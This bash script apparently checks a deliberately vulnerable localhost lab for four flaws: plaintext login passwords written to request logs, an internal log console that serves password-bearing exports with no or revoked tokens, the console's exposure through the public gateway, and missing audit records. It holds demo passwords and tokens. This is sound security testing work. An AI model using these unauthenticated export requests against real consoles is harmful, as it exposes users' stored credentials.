#!/usr/bin/env bash
# main（脆弱構成）で4つの層の問題を再現する。127.0.0.1 上の自分のラボにだけ実行すること。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-21940}"
CONSOLE_PORT="${LAB_CONSOLE_PORT:-21941}"
BASE_URL="http://127.0.0.1:${PORT}"
DIRECT_URL="http://127.0.0.1:${CONSOLE_PORT}"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT

psql_q() {
  docker compose exec -T db psql -U postgres -d lab_logdesk -v ON_ERROR_STOP=1 -t -A -c "$1"
}

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 40); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if printf '%s' "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-logdesk-lab" and d.get("users_seeded")==3 else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: jusnity-logdesk-lab did not become ready on ${BASE_URL} (another service on this port?)" >&2
  exit 1
fi

PROBE_PASS="Probe-Repro-${RANDOM}${RANDOM}-x"
start_log_id="$(psql_q "SELECT coalesce(max(log_id), 0) FROM request_logs;")"
pre_audit="$(psql_q "SELECT count(*) FROM console_access_audit;")"
if ! [[ "$start_log_id" =~ ^[0-9]+$ && "$pre_audit" =~ ^[0-9]+$ ]]; then
  echo "FAIL: could not read baseline counters from db (log_id='${start_log_id}', audit='${pre_audit}')" >&2
  exit 1
fi

echo "=== [1] Log content: login request bodies (incl. passwords) are written to request_logs as-is ==="
code_bad="$(curl -s -o "$TMP_DIR/login_bad.json" -w '%{http_code}' -m 5 -H 'Content-Type: application/json' \
  -d "{\"login_id\": \"taro.yamada@example.invalid\", \"password\": \"${PROBE_PASS}\"}" "${BASE_URL}/api/login")"
code_ok="$(curl -s -o "$TMP_DIR/login_ok.json" -w '%{http_code}' -m 5 -H 'Content-Type: application/json' \
  -d '{"login_id": "090-0000-0022", "password": "Demo-Hanako-Pass-22"}' "${BASE_URL}/api/login")"
if [[ "$code_bad" != "401" || "$code_ok" != "200" ]]; then
  echo "FAIL: login API did not behave as expected (wrong password=${code_bad}, correct password=${code_ok})" >&2
  exit 1
fi
psql_q "SELECT coalesce(json_agg(t)::text, '[]') FROM (SELECT path, status_code, request_body FROM request_logs WHERE log_id > ${start_log_id} ORDER BY log_id) t;" > "$TMP_DIR/new_logs.json"
python3 - "$TMP_DIR/new_logs.json" "$PROBE_PASS" <<'PY'
import json, pathlib, sys
rows = json.loads(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8"))
probe = sys.argv[2]
if len(rows) != 2:
    sys.exit(f"FAIL: expected 2 new request_logs rows, got {len(rows)}")
if probe not in rows[0]["request_body"] or rows[0]["status_code"] != 401:
    sys.exit("FAIL: wrong-password attempt was not logged with the raw password")
if "Demo-Hanako-Pass-22" not in rows[1]["request_body"] or "090-0000-0022" not in rows[1]["request_body"]:
    sys.exit("FAIL: successful login was not logged with the raw login_id / password")
print("REPRODUCED [1]: request_logs now holds the raw login_id and password of both attempts (even the wrong one).")
PY

echo "=== [2] Console authz: no authentication / role / active-account check on the internal log console ==="
code_noauth="$(curl -s -o "$TMP_DIR/export_noauth.ndjson" -w '%{http_code}' -m 5 "${DIRECT_URL}/console/logs/export")"
code_support="$(curl -s -o "$TMP_DIR/logs_support.json" -w '%{http_code}' -m 5 -H 'Authorization: Bearer tok_ops_support' "${DIRECT_URL}/console/logs?limit=5")"
code_former="$(curl -s -o "$TMP_DIR/logs_former.json" -w '%{http_code}' -m 5 -H 'Authorization: Bearer tok_ops_former' "${DIRECT_URL}/console/logs?limit=5")"
if [[ "$code_noauth" != "200" || "$code_support" != "200" || "$code_former" != "200" ]]; then
  echo "FAIL: expected console to answer 200 without proper authorization (noauth=${code_noauth}, support=${code_support}, former=${code_former})" >&2
  exit 1
fi
python3 - "$TMP_DIR/export_noauth.ndjson" "$TMP_DIR/logs_support.json" "$TMP_DIR/logs_former.json" "$PROBE_PASS" <<'PY'
import json, pathlib, sys
lines = [json.loads(x) for x in pathlib.Path(sys.argv[1]).read_text(encoding="utf-8").splitlines() if x.strip()]
probe = sys.argv[4]
bodies = "\n".join(r.get("request_body", "") for r in lines)
for marker in ("Demo-Taro-Pass-11", "Demo-Hanako-Pass-2", "Demo-Ichiro-Pass-33", probe):
    if marker not in bodies:
        sys.exit(f"FAIL: unauthenticated export did not contain expected password marker {marker!r}")
for label, p in (("support", sys.argv[2]), ("former", sys.argv[3])):
    d = json.loads(pathlib.Path(p).read_text(encoding="utf-8"))
    if d.get("count") != 5 or not any(probe in it.get("request_body", "") for it in d.get("items", [])):
        sys.exit(f"FAIL: {label} token did not receive recent log rows")
print(f"REPRODUCED [2]: unauthenticated export returned {len(lines)} rows with passwords; support / deactivated tokens read logs too.")
PY

echo "=== [3] Exposure: the internal console is reachable from the public gateway and a direct host port ==="
code_gw="$(curl -s -o "$TMP_DIR/gw_export.ndjson" -w '%{http_code}' -m 5 "${BASE_URL}/console/logs/export")"
if [[ "$code_gw" != "200" ]] || ! grep -qF "$PROBE_PASS" "$TMP_DIR/gw_export.ndjson"; then
  echo "FAIL: expected ${BASE_URL}/console/logs/export to leak log rows (code=${code_gw})" >&2
  exit 1
fi
direct_ready="$(curl -fsS -m 3 "${DIRECT_URL}/console/ready" || true)"
if ! printf '%s' "$direct_ready" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-logdesk-console-lab" else 1)' 2>/dev/null; then
  echo "FAIL: expected direct console port ${CONSOLE_PORT} to serve jusnity-logdesk-console-lab" >&2
  exit 1
fi
echo "REPRODUCED [3]: public gateway routes /console/* to the internal console, and direct port ${CONSOLE_PORT} is open."

echo "=== [4] Audit: none of the console accesses above were recorded ==="
post_audit="$(psql_q "SELECT count(*) FROM console_access_audit;")"
if [[ "$post_audit" != "$pre_audit" ]]; then
  echo "FAIL: expected 0 new console_access_audit rows on vulnerable main (pre=${pre_audit}, post=${post_audit})" >&2
  exit 1
fi
echo "REPRODUCED [4]: 4 console reads/exports happened, new console_access_audit rows = 0."
echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
